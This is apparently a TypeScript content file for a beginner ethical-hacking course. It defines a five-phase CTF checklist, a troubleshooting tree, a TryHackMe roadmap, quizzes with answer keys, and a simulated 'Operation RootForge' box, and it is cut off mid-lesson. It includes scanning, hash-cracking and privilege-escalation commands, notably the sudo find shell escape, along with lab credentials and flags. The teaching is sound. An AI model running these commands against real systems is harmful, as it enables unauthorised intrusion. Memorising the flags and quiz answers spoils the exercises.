import { ModuleItem, VirtualFileNode } from '../types/academy';

export interface CtfPhaseChecklistItem {
  id: string;
  phaseNumber: number;
  phaseName: string;
  goalSimple: string;
  commands: string[];
  questionsToAsk: string[];
}

export interface StuckDecisionNode {
  id: string;
  symptom: string;
  badge: string;
  likelyCauseSimple: string;
  exactFixCommands: string[];
  proTip: string;
}

export interface RecommendedThmRoom {
  stageLabel: string;
  academySkills: string;
  roomTitle: string;
  platform: 'TryHackMe (Free)' | 'Hack The Box (Starting Point)';
  whyStartHere: string;
}

export const CTF_5_PHASE_CHECKLIST: CtfPhaseChecklistItem[] = [
  {
    id: 'phase-1-recon',
    phaseNumber: 1,
    phaseName: 'Phase 1: Reconnaissance (Knocking on Doors)',
    goalSimple: 'Verify the lab machine is reachable and map every open TCP/UDP port door and service version.',
    commands: [
      'ping -c 3 <TARGET_IP>',
      'nmap -sC -sV -oN initial.nmap <TARGET_IP>',
      'nmap -p- --min-rate 5000 <TARGET_IP>'
    ],
    questionsToAsk: [
      'Which doors are open? (Port 21 FTP, Port 22 SSH, Port 80/443 Web, Port 445 SMB?)',
      'Did Nmap -sC reveal any instant clues like Anonymous FTP or website titles?',
      'Are there any high-numbered doors (like 8080 or 3000) hiding a second website?'
    ]
  },
  {
    id: 'phase-2-enum',
    phaseNumber: 2,
    phaseName: 'Phase 2: Service Enumeration (Checking Every Room)',
    goalSimple: 'Inspect the softest open services first (FTP, SMB, HTTP) to uncover hidden folders, backup files, and notes.',
    commands: [
      'curl -i http://<TARGET_IP>/',
      'curl http://<TARGET_IP>/robots.txt',
      'gobuster dir -u http://<TARGET_IP> -w common.txt -x txt,bak,php',
      'smbclient -L //<TARGET_IP> -N'
    ],
    questionsToAsk: [
      'Did I check View Page Source (HTML comments) and /robots.txt?',
      'Did I add file extensions (-x txt,bak,php) to my gobuster scan?',
      'Do FTP or SMB allow visitor access without a password?'
    ]
  },
  {
    id: 'phase-3-foothold',
    phaseNumber: 3,
    phaseName: 'Phase 3: Gaining Foothold & Capturing user.txt',
    goalSimple: 'Turn a leaked config note, cracked hash, or web parameter bug into an authenticated user shell.',
    commands: [
      'john --format=raw-md5 --wordlist=rockyou.txt hash.txt',
      'ssh username@<TARGET_IP>',
      'cat ~/user.txt'
    ],
    questionsToAsk: [
      'Did I test leaked config credentials on Port 22 (SSH) or the web login form?',
      'If I found a 32-char MD5 hash, did I run john with rockyou.txt?',
      'Once logged in, did I grab user.txt from /home/<user>/user.txt?'
    ]
  },
  {
    id: 'phase-4-privesc',
    phaseNumber: 4,
    phaseName: 'Phase 4: Privilege Escalation & Capturing root.txt',
    goalSimple: 'Audit local Linux permissions, sudo rules, SUID files, and cron jobs to elevate to root (UID 0).',
    commands: [
      'sudo -l',
      'find / -perm -u=s 2>/dev/null',
      'cat /etc/crontab',
      './linpeas.sh'
    ],
    questionsToAsk: [
      'What does sudo -l allow my user to run without a password?',
      'Are there any non-standard SUID binaries listed on GTFOBins?',
      'Is root running a scheduled cron script that has weak permissions?'
    ]
  },
  {
    id: 'phase-5-loot',
    phaseNumber: 5,
    phaseName: 'Phase 5: Documentation & Field Notes (Scratchpad)',
    goalSimple: 'Record every discovered IP, open port, credential pair, and captured flag in your CTF Scratchpad.',
    commands: [
      'whoami && id',
      'hostname && uname -a',
      'cat /root/root.txt'
    ],
    questionsToAsk: [
      'Did I save all discovered usernames and passwords in my CTF Scratchpad?',
      'What was the single root cause misconfiguration on this machine, and how would a defender patch it?'
    ]
  }
];

export const STUCK_DECISION_TREE: StuckDecisionNode[] = [
  {
    id: 'stuck-1',
    symptom: '1. "Nmap says 0 hosts up or shows zero open ports!"',
    badge: 'Recon Blocker',
    likelyCauseSimple:
      'The target machine has a firewall blocking your initial Ping check, OR your Nmap scan only checked the top 1,000 ports and missed a service hiding on a high port number like 8080 or 2222.',
    exactFixCommands: [
      'nmap -Pn -sV <TARGET_IP>',
      'nmap -Pn -p- --min-rate 5000 <TARGET_IP>'
    ],
    proTip:
      'Adding `-Pn` tells Nmap "Skip the ping test and check the doors anyway!" Adding `-p-` forces Nmap to check all 65,535 doors.'
  },
  {
    id: 'stuck-2',
    symptom: '2. "The website on Port 80 looks totally blank or has just one image!"',
    badge: 'Web Enumeration Blocker',
    likelyCauseSimple:
      'CTF authors love putting a boring landing page on `/` while hiding the real clues inside HTML comments, `/robots.txt`, or unlisted `.txt` and `.bak` files.',
    exactFixCommands: [
      'curl -i http://<TARGET_IP>/',
      'curl http://<TARGET_IP>/robots.txt',
      'gobuster dir -u http://<TARGET_IP> -w common.txt -x txt,bak,php,html'
    ],
    proTip:
      'Plain `gobuster` only looks for folder names. Adding `-x txt,bak,php` tells it to hunt for backup notes and scripts too!'
  },
  {
    id: 'stuck-3',
    symptom: '3. "I found a username and password (or hash), now what?"',
    badge: 'Foothold Pivot',
    likelyCauseSimple:
      'Administrators reuse passwords everywhere! If you found a password inside an FTP note or web config file, try it immediately on Port 22 (SSH) or the website’s `/login` page.',
    exactFixCommands: [
      'john --format=raw-md5 --wordlist=rockyou.txt hash.txt',
      'ssh <found_user>@<TARGET_IP>'
    ],
    proTip:
      'Don’t know the username? Read `/etc/passwd` (via LFI) or check the author name inside website comments and PDF metadata!'
  },
  {
    id: 'stuck-4',
    symptom: '4. "I got user.txt, but I have no idea how to become root!"',
    badge: 'PrivEsc Blocker',
    likelyCauseSimple:
      'You haven’t checked the Big 3 Linux permission mistakes yet: allowed `sudo` commands, SUID superpower files, or root cron tasks.',
    exactFixCommands: [
      'sudo -l',
      'find / -perm -u=s 2>/dev/null',
      'cat /etc/crontab',
      'ls -la /home/* /var/www/html'
    ],
    proTip:
      'Whenever `sudo -l` or `find / -perm -u=s` shows a program name (like `find`, `vim`, `python3`, `tar`, `less`), search that exact word on GTFOBins!'
  },
  {
    id: 'stuck-5',
    symptom: '5. "My terminal is flooded with Permission Denied errors!"',
    badge: 'Linux Command Noise',
    likelyCauseSimple:
      'When running whole-computer searches like `find /` or `grep -rn` as a regular user, Linux prints an error line for every system folder you aren’t allowed to open.',
    exactFixCommands: [
      'find / -name "*flag*" 2>/dev/null',
      'find / -perm -u=s 2>/dev/null'
    ],
    proTip:
      'Always tack `2>/dev/null` onto the end of `find` searches to send error spam (`channel 2`) straight into the Linux black hole!'
  }
];

export const RECOMMENDED_THM_ROADMAP: RecommendedThmRoom[] = [
  {
    stageLabel: 'After Stage 0 & 2 (Linux Foundation)',
    academySkills: 'pwd, ls -la, cd, cat, find, grep, pipes (|), chmod, sudo',
    roomTitle: 'Linux Fundamentals Part 1, 2 & 3',
    platform: 'TryHackMe (Free)',
    whyStartHere:
      'You will breeze through all three rooms in under an hour because you already practiced hidden dot-files, `find 2>/dev/null`, and `-rwxr-xr-x` permissions here!'
  },
  {
    stageLabel: 'After Stage 1 & 3 (Recon & Enumeration)',
    academySkills: 'ping, nmap -sC -sV, curl -i, robots.txt, gobuster, ftp, smbclient -N',
    roomTitle: 'Nmap Live Host Discovery & Basic Pentesting',
    platform: 'TryHackMe (Free)',
    whyStartHere:
      'Applies your exact Stage 3 checklist: scanning open doors, running Gobuster on Port 80, checking SMB shares, and finding leaked staff notes.'
  },
  {
    stageLabel: 'After Stage 4 (Web Bugs, Shells & Hashes)',
    academySkills: 'IDOR (?id=1), LFI (../etc/passwd), nc -lvnp, john + rockyou.txt',
    roomTitle: 'Pickle Rick & Crack the Hash',
    platform: 'TryHackMe (Free)',
    whyStartHere:
      'Pickle Rick is a beloved beginner web CTF where you inspect page source, find hidden files, and run Linux commands to find 3 ingredients.'
  },
  {
    stageLabel: 'After Stage 5 (Privilege Escalation & Full Boxes)',
    academySkills: 'sudo -l, find / -perm -u=s, GTFOBins, /etc/crontab, LinPEAS',
    roomTitle: 'Linux PrivEsc & Simple CTF / Kenobi',
    platform: 'TryHackMe (Free)',
    whyStartHere:
      'Your first true end-to-end "Boot-to-Root" boxes where you capture both `user.txt` and `root.txt` using SUID binaries and GTFOBins!'
  }
];

const MODULE_14_FILESYSTEM: Record<string, VirtualFileNode> = {
  home: {
    name: 'home',
    type: 'dir',
    permissions: 'drwxr-xr-x',
    owner: 'root',
    children: {
      cadet: {
        name: 'cadet',
        type: 'dir',
        permissions: 'drwxr-xr-x',
        owner: 'cadet',
        children: {
          'battle_plan.txt': {
            name: 'battle_plan.txt',
            type: 'file',
            permissions: '-rw-r--r--',
            owner: 'cadet',
            content: [
              '=================================================================',
              'CYBERFORGE 5-PHASE CTF BATTLE PLAN',
              '=================================================================',
              'Phase 1: Recon      -> nmap -sC -sV <IP>',
              'Phase 2: Enum       -> gobuster dir -u http://<IP> -w common.txt',
              'Phase 3: Foothold   -> Inspect leaked notes / hashes -> ssh user@<IP>',
              'Phase 4: PrivEsc    -> sudo -l & find / -perm -u=s 2>/dev/null',
              'Phase 5: Loot/Notes -> Capture user.txt & root.txt!',
              '',
              'Battle Plan Verification Flag: flag{five_phase_battle_plan_ready_14}',
              '================================================================='
            ].join('\n')
          }
        }
      }
    }
  }
};

const MODULE_15_FILESYSTEM: Record<string, VirtualFileNode> = {
  home: {
    name: 'home',
    type: 'dir',
    permissions: 'drwxr-xr-x',
    owner: 'root',
    children: {
      cadet: {
        name: 'cadet',
        type: 'dir',
        permissions: 'drwxr-xr-x',
        owner: 'cadet',
        children: {
          'operation_rootforge_brief.txt': {
            name: 'operation_rootforge_brief.txt',
            type: 'file',
            permissions: '-rw-r--r--',
            owner: 'cadet',
            content: [
              '=================================================================',
              'FINAL BOSS SIMULATED CTF BOX: "OPERATION ROOTFORGE" (10.10.250.99)',
              '=================================================================',
              'Mission: Conquer your first complete Boot-to-Root machine by',
              '         capturing BOTH user.txt AND root.txt!',
              '',
              '1. Recon:     nmap 10.10.250.99',
              '2. Web Enum:  gobuster dir -u http://10.10.250.99 -w common.txt',
              '3. Read Note: curl http://10.10.250.99/forge-notes.txt',
              '4. Foothold:  ssh forgeuser@10.10.250.99   (Reveals user.txt!)',
              '5. PrivEsc:   sudo -l  -->  sudo find . -exec /bin/sh \\; -quit',
              '              (Escalates to root and reveals root.txt!)',
              '================================================================='
            ].join('\n')
          },
          'common.txt': {
            name: 'common.txt',
            type: 'file',
            permissions: '-rw-r--r--',
            owner: 'cadet',
            content: 'index.html\nrobots.txt\nforge-notes.txt\nadmin'
          }
        }
      },
      forgeuser: {
        name: 'forgeuser',
        type: 'dir',
        permissions: 'drwxr-xr-x',
        owner: 'forgeuser',
        children: {
          'user.txt': {
            name: 'user.txt',
            type: 'file',
            permissions: '-rw-r--r--',
            owner: 'forgeuser',
            content: 'flag{rootforge_user_foothold_15}'
          }
        }
      }
    }
  },
  root: {
    name: 'root',
    type: 'dir',
    permissions: 'drwx------',
    owner: 'root',
    children: {
      'root.txt': {
        name: 'root.txt',
        type: 'file',
        permissions: '-rw-------',
        owner: 'root',
        content: 'flag{operation_rootforge_grandmaster_15}'
      }
    }
  }
};

export const STAGE5_MODULE_14: ModuleItem = {
  id: 'mod-14',
  stageId: 'stage-5',
  number: 14,
  title: 'Module 14: The TryHackMe / Hack The Box Battle Plan',
  summary:
    'Your repeatable 5-Phase CTF Checklist (Recon -> Enum -> Foothold -> PrivEsc -> Loot), interactive "What To Do When Stuck" decision tree, and recommended free TryHackMe roadmap.',
  unlocked: true,
  lessons: [
    {
      id: 'lesson-14-1',
      moduleId: 'mod-14',
      number: '14.1',
      title: 'The TryHackMe & Hack The Box Battle Plan (Never Feel Lost Again)',
      subtitle:
        'A repeatable 5-Phase CTF Checklist, an interactive "What To Do When You Are Stuck" troubleshooter, and your exact free room roadmap.',
      estimatedMinutes: 18,
      xp: 350,
      analogy: {
        objectTitle:
          'The Airline Pilot’s Pre-Flight Checklist: Why Pros Never Rely on Memory Under Pressure',
        simpleStory:
          'Even airline pilots with 20,000 hours of flying experience never take off from memory—they follow a printed **Pre-Flight Checklist** every single time so they never miss an obvious switch. Solving a TryHackMe or Hack The Box room works the exact same way! Beginners stare at a blank terminal thinking *"What command do I type first?"* Pros simply run through the **5-Phase CTF Checklist**:\n1. **Recon** (Knock on every door with `nmap`)\n2. **Enum** (Search web folders with `gobuster`/`curl` and file shares with `ftp`/`smbclient`)\n3. **Foothold** (Use leaked notes, LFI, or cracked hashes to log in and grab `user.txt`)\n4. **PrivEsc** (Run `sudo -l`, SUID `find`, and `/etc/crontab` to become `root` and grab `root.txt`)\n5. **Loot & Notes** (Save every clue in your Scratchpad)',
        technicalStory:
          'Structured penetration testing methodologies (such as PTES and OSSTMM) divide engagements into deterministic phases: Active Reconnaissance, Service Enumeration, Initial Access (Foothold), Local Privilege Escalation, and Post-Exploitation Documentation. Following a standardized workflow prevents rabbit-holing and ensures complete coverage of the target attack surface.',
        mappings: [
          {
            realWorld: 'Phase 1: Walking Around the Building Checking Doors',
            cyberTerm: 'Reconnaissance (ping + nmap)',
            plainMeaning:
              'Confirm the target IP responds and scan all open ports and service versions (`nmap -sC -sV`).'
          },
          {
            realWorld: 'Phase 2: Looking Inside Unlocked Lobby Rooms & Mailboxes',
            cyberTerm: 'Enumeration (gobuster, curl, ftp, smbclient)',
            plainMeaning:
              'Hunt for hidden web files (`-x txt,bak,php`), HTML comments, `/robots.txt`, and anonymous file shares.'
          },
          {
            realWorld: 'Phase 3: Getting Your First Employee Badge Inside the Building',
            cyberTerm: 'Foothold (user.txt)',
            plainMeaning:
              'Use a discovered password, cracked MD5 hash (`john`), or web flaw to get an interactive shell as a standard Linux user.'
          },
          {
            realWorld: 'Phase 4: Finding the Building Manager’s Master Keycard',
            cyberTerm: 'Privilege Escalation (root.txt)',
            plainMeaning:
              'Check `sudo -l`, SUID binaries (`find / -perm -u=s 2>/dev/null`), GTFOBins, and `/etc/crontab` to become `root` (UID 0).'
          },
          {
            realWorld: 'Phase 5: Writing Down Safe Combinations in Your Detective Notebook',
            cyberTerm: 'Loot & Notes (CTF Scratchpad)',
            plainMeaning:
              'Keep every IP, open port, username, password, and flag organized so you never lose track mid-room.'
          }
        ]
      },
      visualModel: {
        title: 'The 5-Phase CTF Loop: From Target IP to Root Flag',
        type: 'ctf-vpn-bridge',
        subtitleSimple:
          'Click through the 4 core transitions below, then test the interactive 5-Phase Checklist and "What To Do When Stuck" Decision Tree cards right below!',
        subtitleTechnical:
          'Review the end-to-end operational loop before launching the Final Boss simulation in Module 15.',
        steps: [
          {
            id: 'mod14-step-1',
            label: '1. Phase 1 → Phase 2: Turn Open Ports into Enumeration Tasks',
            actor: 'Nmap to Service Tools',
            simpleDesc:
              'Never stop after running Nmap! Every open port triggers a specific Phase 2 tool: Port 80/443 triggers `curl` + `gobuster`; Port 21 triggers `ftp anonymous`; Port 445 triggers `smbclient -L //IP -N`.',
            technicalDesc:
              'Map discovered Layer 4 sockets directly to protocol-specific enumeration utilities.',
            packetOrCommandPreview:
              'Port 21 Open  -->  ftp anonymous@<IP>\nPort 80 Open  -->  curl -i http://<IP> && gobuster dir -u http://<IP> -w common.txt -x txt,bak\nPort 445 Open -->  smbclient -L //<IP> -N'
          },
          {
            id: 'mod14-step-2',
            label: '2. Phase 2 → Phase 3: Turn Enumeration Clues into a Foothold (`user.txt`)',
            actor: 'Credentials / Web Flaws to Shell',
            simpleDesc:
              'Phase 2 almost always reveals either a leaked note (`/backup_note.txt`), a vulnerable URL parameter (`?file=`), or a password hash. Crack the hash with `john` and test the credentials on Port 22 (`ssh user@IP`) to capture `user.txt`!',
            technicalDesc:
              'Pivot from unauthenticated information disclosure to authenticated shell access via credential reuse or reverse shell execution.',
            packetOrCommandPreview:
              'Found Hash   -->  john --format=raw-md5 --wordlist=rockyou.txt hash.txt\nFound Creds  -->  ssh user@<IP>\nFirst Trophy -->  cat ~/user.txt'
          },
          {
            id: 'mod14-step-3',
            label: '3. Phase 3 → Phase 4: Turn Normal User into `root` (`root.txt`)',
            actor: 'Local PrivEsc Checklist',
            simpleDesc:
              'Once inside the Linux server, run your Big 3 PrivEsc checks in order: 1) `sudo -l`, 2) `find / -perm -u=s 2>/dev/null`, 3) `cat /etc/crontab`. Cross-check any interesting binary on GTFOBins to pop a `root` shell!',
            technicalDesc:
              'Enumerate local privilege boundaries (`/etc/sudoers`, SUID bits, cron schedules) and execute GTFOBins escalation primitives.',
            packetOrCommandPreview:
              '1. sudo -l\n2. find / -perm -u=s 2>/dev/null\n3. cat /etc/crontab\nSecond Trophy -->  cat /root/root.txt'
          },
          {
            id: 'mod14-step-4',
            label: '4. Escaping Rabbit Holes When You Feel Stuck',
            actor: ' Anti-Rabbit-Hole Rule',
            simpleDesc:
              'If you spend more than 15 minutes trying to guess a password or staring at one port, STOP! Step back and ask: "Did I check `-x txt,bak` in Gobuster? Did I check `-p-` in Nmap? Did I check HTML source comments?" Use the interactive Decision Tree below whenever you hit a wall!',
            technicalDesc:
              'Time-box enumeration vectors to 15 minutes before re-evaluating unexamined ports, file extensions, or secondary virtual hosts.',
            packetOrCommandPreview:
              '15-MINUTE RULE:\nStuck for 15 mins? -> Re-read your Nmap output -> Check missed flags (-Pn, -p-, -x txt,bak) -> Check HTML comments!'
          }
        ]
      },
      commands: [
        {
          level: 'Baby Step',
          title: 'Phase 1 & 2 Starter Combo: Nmap Scan + Front-Page Inspection',
          fullCommand: 'nmap -sC -sV 10.10.250.99 && curl -i http://10.10.250.99',
          summarySimple:
            'Knocks on the target’s doors with safe scripts and version checks, then immediately inspects the website’s HTTP headers and HTML source code.',
          summaryTechnical:
            'Executes service/script discovery via Nmap followed by HTTP header and body inspection with `curl -i`.',
          sampleOutput:
            '22/tcp open ssh OpenSSH 8.9p1\n80/tcp open http Apache 2.4.52\n---\nHTTP/1.1 200 OK\n<!-- Dev Note: Check gobuster with common.txt -->',
          tokens: [
            {
              part: 'nmap -sC -sV 10.10.250.99',
              role: 'command',
              simpleMeaning: 'Phase 1 Recon: Identifies open doors, software versions (`-sV`), and quick script clues (`-sC`).',
              technicalMeaning: 'Nmap default NSE script and version scan.'
            },
            {
              part: '&&',
              role: 'operator',
              simpleMeaning: 'Chains Phase 2 immediately after Phase 1 finishes.',
              technicalMeaning: 'Logical AND command operator.'
            },
            {
              part: 'curl -i http://10.10.250.99',
              role: 'command',
              simpleMeaning: 'Phase 2 Web Peek: Fetches HTTP response headers (`-i`) and HTML source comments.',
              technicalMeaning: 'HTTP GET request including response headers.'
            }
          ]
        },
        {
          level: 'Real Usage',
          title: 'Phase 2 Deep Web Hunt: Gobuster with Backup & Text Extensions',
          fullCommand: 'gobuster dir -u http://10.10.250.99 -w common.txt -x txt,bak,php',
          summarySimple:
            'Hunts for hidden folders AND hidden `.txt`, `.bak`, and `.php` files so no developer sticky note can hide from you.',
          summaryTechnical:
            'Performs dictionary-based HTTP directory and file extension enumeration.',
          sampleOutput:
            '/index.html           (Status: 200)\n/robots.txt           (Status: 200)\n/forge-notes.txt      (Status: 200)',
          tokens: [
            {
              part: 'gobuster dir',
              role: 'command',
              simpleMeaning: 'Launches Gobuster in directory/file hunting mode.',
              technicalMeaning: 'Gobuster `dir` subcommand.'
            },
            {
              part: '-u http://10.10.250.99 -w common.txt',
              role: 'flag',
              simpleMeaning: 'Targets URL `http://10.10.250.99` using the `common.txt` wordlist.',
              technicalMeaning: 'Target URL and wordlist path arguments.'
            },
            {
              part: '-x txt,bak,php',
              role: 'flag',
              simpleMeaning: 'Tests `.txt`, `.bak`, and `.php` endings on every word in the wordlist!',
              technicalMeaning: 'File extension list appended to candidate words.'
            }
          ]
        },
        {
          level: 'CTF Power Move',
          title: 'Phase 4 One-Line PrivEsc Audit: Sudo Rules + SUID Superpower Hunt',
          fullCommand: 'sudo -l && find / -perm -u=s 2>/dev/null',
          summarySimple:
            'Runs the two highest-yield Linux Privilege Escalation checks back-to-back: checking your allowed `sudo` commands and hunting all SUID binaries across `/`!',
          summaryTechnical:
            'Chains `/etc/sudoers` privilege listing (`sudo -l`) with full-filesystem SUID binary discovery (`find / -perm -u=s 2>/dev/null`).',
          sampleOutput:
            'User forgeuser may run: (root) NOPASSWD: /usr/bin/find\n---\n/usr/bin/passwd\n/usr/bin/sudo\n/usr/bin/find',
          tokens: [
            {
              part: 'sudo -l',
              role: 'command',
              simpleMeaning: 'Checks which commands you are allowed to run as `root`.',
              technicalMeaning: 'Lists permitted sudo commands.'
            },
            {
              part: '&&',
              role: 'operator',
              simpleMeaning: 'Runs the SUID search immediately after `sudo -l`.',
              technicalMeaning: 'Logical AND operator.'
            },
            {
              part: 'find / -perm -u=s 2>/dev/null',
              role: 'command',
              simpleMeaning: 'Finds every program on the computer wearing the SUID (`-rwsr-xr-x`) root badge while muting permission errors.',
              technicalMeaning: 'Locates SUID files across `/` while discarding `stderr`.'
            }
          ]
        }
      ],
      ctfBridge: {
        roomName: 'Your Complete Free TryHackMe & Hack The Box Roadmap',
        platform: 'TryHackMe',
        scenarioSimple:
          'You now have the exact mental model, Linux terminal fluency, and 5-Phase Battle Plan to tackle real rooms on TryHackMe and Hack The Box! Use the interactive 5-Phase Checklist and Stuck Troubleshooter above, save the checklist to your Scratchpad, and complete the quick verification lab below before entering Module 15: Final Boss ("Operation RootForge")!',
        scenarioTechnical:
          'Apply the 5-Phase methodology across progressive TryHackMe and HTB Starting Point machines, keeping structured notes in your Scratchpad.',
        clueToLookFor:
          'Before starting any CTF room, open your CTF Scratchpad and paste the 5 headers: `1. Recon`, `2. Enum`, `3. Foothold`, `4. PrivEsc`, `5. Flags`.',
        numberOneMistake:
          'Jumping randomly between 5 different tools without writing down what ports were open or which credentials you already tested.',
        proTip:
          'Click "Send 5-Phase Checklist to Scratchpad" inside the interactive Battle Plan widget above so your checklist stays with you inside Module 15!'
      },
      lab: {
        id: 'lab-14-1',
        title: 'Micro-Lab 14: Review Your 5-Phase Battle Plan File & Unlock the Final Boss',
        scenarioSimple:
          'Before facing the Final Boss in Module 15, verify your battle plan in the terminal below! Run `ls -la` and `cat battle_plan.txt` to inspect the 5-Phase summary and submit the Battle Plan Readiness Flag (`flag{five_phase_battle_plan_ready_14}`)!',
        scenarioTechnical:
          'Inspect `battle_plan.txt` in `/home/cadet` using `cat battle_plan.txt` and submit the readiness flag to unlock Module 15.',
        targetIp: '10.10.10.14 (Battle Plan Briefing)',
        initialDir: '/home/cadet',
        username: 'cadet',
        hostname: 'cyberforge-command',
        flagValue: 'flag{five_phase_battle_plan_ready_14}',
        xpReward: 350,
        objectives: [
          {
            id: 'obj-14-1',
            label: 'Read your 5-Phase CTF Battle Plan (`cat battle_plan.txt`)',
            checkCommandOrOutput: 'battle_plan.txt|flag{five_phase_battle_plan_ready_14}'
          },
          {
            id: 'obj-14-2',
            label: 'Submit `flag{five_phase_battle_plan_ready_14}` to unlock the Final Boss!',
            checkCommandOrOutput: 'flag{five_phase_battle_plan_ready_14}'
          }
        ],
        hints: [
          'Hint 1: Type `ls -la` to see the briefing file in your home folder.',
          'Hint 2: Type `cat battle_plan.txt` to read the 5-Phase CTF Battle Plan.',
          'Reveal Step: Run `cat battle_plan.txt` and submit `flag{five_phase_battle_plan_ready_14}`!'
        ],
        filesystem: MODULE_14_FILESYSTEM
      },
      quizQuestion: {
        question:
          'What is the correct order of the 5-Phase CTF Battle Plan when you are handed a brand-new target IP address?',
        options: [
          'PrivEsc -> Reboot -> Delete Logs -> Guess SSH Passwords -> Ping',
          '1. Recon (Nmap) -> 2. Enum (Gobuster/SMB/FTP) -> 3. Foothold (user.txt) -> 4. PrivEsc (root.txt) -> 5. Loot/Notes',
          'Try random passwords on Port 22 for two hours before running Nmap',
          'Run LinPEAS on your own laptop before scanning the target'
        ],
        correctIndex: 1,
        explanation:
          'Spot on! Following `Recon -> Enum -> Foothold -> PrivEsc -> Loot/Notes` in order keeps you calm, organized, and unstoppable in any CTF room!'
      },
      quizQuestions: [
        {
          question:
            'Question 1 of 4: You start a CTF room and run `nmap 10.10.50.20`, and Nmap says "Host seems down" even though you know the machine is running. Which flag from our Stuck Decision Tree fixes this?',
          options: [
            '`nmap -Pn 10.10.50.20` (Tells Nmap to skip the ping check and scan the port doors directly)',
            '`chmod 777`',
            '`cat /etc/passwd`',
            '`clear`'
          ],
          correctIndex: 0,
          explanation:
            'Correct! `-Pn` bypasses the initial ping discovery check when a firewall blocks ICMP Echo requests.'
        },
        {
          question:
            'Question 2 of 4: Plain `gobuster dir -u http://IP -w common.txt` found zero folders on Port 80. What flag should you add to also hunt for hidden backup notes and scripts?',
          options: [
            '`-x txt,bak,php`',
            '`-l`',
            '`2>/dev/null`',
            '`-sU`'
          ],
          correctIndex: 0,
          explanation:
            'Spot on! Adding `-x txt,bak,php` tells Gobuster to test file extensions like `/backup.txt` and `/config.bak`.'
        },
        {
          question:
            'Question 3 of 4: Once you log into a target Linux server as a regular user and capture `user.txt`, what are the first three Phase 4 (PrivEsc) commands you should run?',
          options: [
            '`sudo -l`, `find / -perm -u=s 2>/dev/null`, and `cat /etc/crontab`',
            '`ping`, `curl`, and `gobuster`',
            '`smbclient`, `ftp`, and `whois`',
            '`rm`, `mv`, and `cp`'
          ],
          correctIndex: 0,
          explanation:
            'Nailed it! Checking allowed `sudo` rules, SUID binaries, and scheduled root cron jobs covers the vast majority of CTF privilege escalation paths.'
        },
        {
          question:
            'Question 4 of 4: Why should you keep your CTF Scratchpad open while working through a TryHackMe or Hack The Box machine?',
          options: [
            'Because typing notes makes Nmap scan faster',
            'So you systematically track every open port, hidden URL, leaked username/password, and flag without losing clues or repeating dead ends',
            'Because Linux requires a scratchpad to run `/bin/bash`',
            'So you don’t have to run `ls -la`'
          ],
          correctIndex: 1,
          explanation:
            'Exactly! Great notes are a hacker’s superpower—saving every credential and open port in your Scratchpad turns complex boxes into clear puzzles.'
        }
      ]
    }
  ]
};

export const STAGE5_MODULE_15: ModuleItem = {
  id: 'mod-15',
  stageId: 'stage-5',
  number: 15,
  title: 'Module 15: Final Boss Simulated CTF Box ("Operation RootForge")',
  summary:
    'Full end-to-end Boot-to-Root graduation challenge combining Stages 2–5: Nmap -> Gobuster -> Leaked Note -> SSH Foothold (user.txt) -> Sudo/SUID PrivEsc (root.txt) to earn your "CTF Ready" badge!',
  unlocked: true,
  lessons: [
    {
      id: 'lesson-15-1',
      moduleId: 'mod-15',
      number: '15.1',
      title: 'Final Boss Simulated CTF Box: "Operation RootForge" (Boot-to-Root)',
      subtitle:
        'Your graduation challenge! Combine Reconnaissance, Web Enumeration, SSH Foothold, and Linux Privilege Escalation on 10.10.250.99 to capture BOTH user.txt and root.txt and unlock your "CTF Ready" Badge!',
      estimatedMinutes: 30,
      xp: 700,
      analogy: {
        objectTitle:
          'The Boot-to-Root Graduation Heist: From Outside the Building all the Way to the Penthouse Master Vault',
        simpleStory:
          'Welcome to **Operation RootForge (`10.10.250.99`)**—your final graduation challenge! In cybersecurity, taking a machine from zero knowledge all the way to full administrator control is called **"Boot-to-Root"**. Look at how far you have come since Module 1: you started without knowing what a directory, an IP address, or a port was. Today, you are going to execute a complete 5-phase ethical hacking operation inside our simulated terminal:\n1. **Phase 1 (Recon):** Run `nmap 10.10.250.99` to discover Port 22 (SSH) and Port 80 (HTTP).\n2. **Phase 2 (Web Enum):** Run `gobuster dir -u http://10.10.250.99 -w common.txt` to uncover a hidden DevOps memo (`/forge-notes.txt`) and read it with `curl http://10.10.250.99/forge-notes.txt`.\n3. **Phase 3 (Foothold & `user.txt`):** Use the leaked credentials (`forgeuser : ForgeMaster2026!`) to log into `ssh forgeuser@10.10.250.99` and capture your first trophy: **`user.txt`** (`flag{rootforge_user_foothold_15}`)!\n4. **Phase 4 (PrivEsc & `root.txt`):** Check `sudo -l` or `find / -perm -u=s 2>/dev/null`, spot `/usr/bin/find`, trigger your GTFOBins escalation (`sudo find . -exec /bin/sh \\; -quit`), and capture the ultimate trophy: **`root.txt`** (`flag{operation_rootforge_grandmaster_15}`)!',
        technicalStory:
          'Operation RootForge (`10.10.250.99`) integrates all five stages of the curriculum into a cohesive Boot-to-Root assessment: TCP port discovery (`nmap`), HTTP directory brute-forcing (`gobuster`), credential extraction (`curl`), SSH lateral authentication (`ssh forgeuser@10.10.250.99`) for `user.txt`, and local privilege escalation via `/etc/sudoers` / SUID `find` GTFOBins abuse to achieve `UID 0` (`root`) and retrieve `/root/root.txt`.',
        mappings: [
          {
            realWorld: 'Step 1: Scanning the Final Boss Building Doors',
            cyberTerm: 'nmap 10.10.250.99',
            plainMeaning: 'Reveals Port 22 (OpenSSH) and Port 80 (RootForge Web Server).'
          },
          {
            realWorld: 'Step 2: Finding & Reading the Hidden DevOps Sticky Note',
            cyberTerm: 'gobuster + curl http://10.10.250.99/forge-notes.txt',
            plainMeaning: 'Finds `/forge-notes.txt` on Port 80 and reveals `forgeuser : ForgeMaster2026!`.'
          },
          {
            realWorld: 'Step 3: Walking Through the Staff Door for Trophy #1 (user.txt)',
            cyberTerm: 'ssh forgeuser@10.10.250.99',
            plainMeaning: 'Logs in via SSH as `forgeuser` and prints `flag{rootforge_user_foothold_15}`.'
          },
          {
            realWorld: 'Step 4: Using the Master Keycard Shortcut for Trophy #2 (root.txt)',
            cyberTerm: 'sudo -l  &&  sudo find . -exec /bin/sh \\; -quit',
            plainMeaning: 'Escalates from `forgeuser` to `root` (UID 0) and prints `flag{operation_rootforge_grandmaster_15}`!'
          }
        ]
      },
      cyberLinuxBridge: {
        title: 'Full-Circle Cyber–Linux Mastery: How Every Stage 0–5 Skill Unlocks Operation RootForge',
        whyItMattersSimple:
